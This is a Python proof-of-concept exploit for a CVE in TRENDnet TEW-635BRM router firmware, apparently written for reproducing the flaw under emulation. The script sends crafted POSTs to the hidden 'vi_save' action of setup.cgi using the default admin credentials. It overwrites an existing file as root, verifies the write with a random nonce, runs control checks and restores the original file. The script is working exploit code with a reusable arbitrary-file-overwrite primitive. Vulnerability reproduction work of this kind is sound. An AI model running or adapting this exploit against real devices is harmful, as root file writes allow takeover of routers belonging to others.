#!/usr/bin/env python3
"""CVE-2026-151115 -- TRENDnet TEW-635BRM 1.00.1C setup.cgi hidden action
`vi_save`: authenticated arbitrary file overwrite as root (CWE-73).

Chain (all in the real firmware binaries, MIPS BE, running under QEMU malta):

    POST /setup.cgi  (Basic admin:password)
        todo=vi_save & next_file=system_command.htm
        savetopath=<existing path> & outlog_Display=<content>
      -> setup.cgi (root) access(path, F_OK) == 0
      -> COMMAND("ECHO=%s=:%s", path, content)  -> /tmp/cmd_agent FIFO
      -> cmd_agent_ap (root daemon) overwrites <path> with <content>

No character filtering: arbitrary bytes, including newlines, can be written.

EVIDENCE CHANNEL
----------------
The PoC overwrites the existing file /usr/www/blank.htm (which the web server
serves over HTTP) with a fresh random 128-bit nonce, then GETs /blank.htm over
HTTP and compares the returned body with the nonce byte-for-byte.
Control 1: the nonce does not equal the file's previous content.
Control 2: a vi_save with a non-existent savetopath changes nothing (the
           access() gate) -- GET of that path returns 404.
Cleanup: the original blank.htm content is written back through the same
primitive and re-read.

HTTP 200 alone is NOT treated as evidence; the returned file body is.
"""
import argparse
import base64
import http.client
import os
import re
import sys
import time
import urllib.parse

USER, PASS = "admin", "password"


def http_req(host, port, method, path, body=None, timeout=40):
    headers = {"Content-Type": "application/x-www-form-urlencoded"}
    headers["Authorization"] = "Basic " + base64.b64encode(
        ("%s:%s" % (USER, PASS)).encode()).decode()
    try:
        c = http.client.HTTPConnection(host, port, timeout=timeout)
        c.request(method, path, body=body, headers=headers)
        r = c.getresponse()
        data = r.read()
        st = r.status
        c.close()
        return st, data
    except Exception as e:
        return 0, ("<request failed: %s>" % e).encode()


def get(host, port, path, retries=3):
    st, body = 0, b""
    for _ in range(retries):
        st, body = http_req(host, port, "GET", path)
        if st in (200, 404):
            break
        time.sleep(1)
    return st, body


def vi_save(host, port, path, content_bytes):
    """POST the hidden vi_save action."""
    form = urllib.parse.urlencode({
        "todo": "vi_save",
        "next_file": "system_command.htm",
        "savetopath": path,
        "outlog_Display": content_bytes.decode("latin1"),
    }, encoding="latin1")
    return http_req(host, port, "POST", "/setup.cgi", form)


def main():
    import urllib.request  # noqa: F401  (not used; kept for parity)
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="http://host:port")
    ap.add_argument("--timeout", type=int, default=40)
    a = ap.parse_args()

    m = re.match(r"^http://([^/:]+):(\d+)$", a.target.rstrip("/"))
    if not m:
        print("bad --target, expected http://host:port")
        print("REPRO_VERDICT: FAIL bad --target")
        return 2
    host, port = m.group(1), int(m.group(2))

    nonce = os.urandom(8).hex()
    target = "/usr/www/blank.htm"
    absent = "/usr/www/absent-%s.txt" % nonce

    rows = []
    ok = True

    def check(kind, desc, observed, holds):
        nonlocal ok
        rows.append((kind, desc, str(observed)[:80], bool(holds)))
        if not holds:
            ok = False

    # -- setup: authenticated web UI reachable --------------------------------
    st, body = get(host, port, "/index.htm")
    check("setup", "authenticated GET /index.htm", "HTTP %d, %d bytes" % (st, len(body)),
          st == 200 and len(body) > 300)

    # -- original content of the victim file ---------------------------------
    st, orig = get(host, port, "/blank.htm")
    check("setup", "victim file %s exists and is served over HTTP" % target,
          "HTTP %d, %d bytes" % (st, len(orig)), st == 200 and len(orig) > 0)
    check("control", "nonce is not already the file content",
          "%r" % orig[:30], nonce.encode() not in orig)

    # -- control: non-existent target is refused by the access() gate --------
    st, _ = vi_save(host, port, absent, ("gate-" + nonce).encode())
    time.sleep(1)
    st2, b2 = get(host, port, "/" + absent.rsplit("/", 1)[1])
    check("control", "vi_save to non-existent path creates nothing",
          "POST HTTP %d, GET HTTP %d" % (st, st2), st2 == 404)

    # -- exploit: overwrite the existing file with the nonce -----------------
    payload = (nonce + "\n").encode()
    st, _ = vi_save(host, port, target, payload)
    check("exploit", "POST todo=vi_save to %s" % target, "HTTP %d" % st, st == 200)

    # cmd_agent_ap handles the FIFO asynchronously; poll briefly.
    got = b""
    for _ in range(6):
        time.sleep(0.5)
        gs, got = get(host, port, "/blank.htm")
        if got.strip() == nonce.encode():
            break
    check("exploit", "file content equals the random nonce (read back over HTTP)",
          "HTTP %d %r" % (gs, got[:40]), got.strip() == nonce.encode())

    # -- cleanup: restore original content through the same primitive --------
    st, _ = vi_save(host, port, target, orig)
    time.sleep(1)
    restored = b""
    for _ in range(6):
        rs, restored = get(host, port, "/blank.htm")
        if restored == orig:
            break
        time.sleep(0.5)
    check("cleanup", "original content restored via vi_save",
          "HTTP %d, %d bytes" % (rs, len(restored)), restored == orig)

    print("%-8s %-62s %-82s %s" % ("kind", "check", "observed", "holds?"))
    print("-" * 170)
    for kind, desc, observed, holds in rows:
        print("%-8s %-62s %-82s %s" % (kind, desc[:62], observed, "YES" if holds else "no"))
    print()
    if ok:
        print("REPRO_VERDICT: PASS authenticated vi_save overwrote existing file %s "
              "as root (nonce %s read back over HTTP via GET /blank.htm; "
              "access() gate control returned 404)" % (target, nonce))
        return 0
    print("REPRO_VERDICT: FAIL arbitrary file overwrite not confirmed (see checks above)")
    return 1


if __name__ == "__main__":
    sys.exit(main())
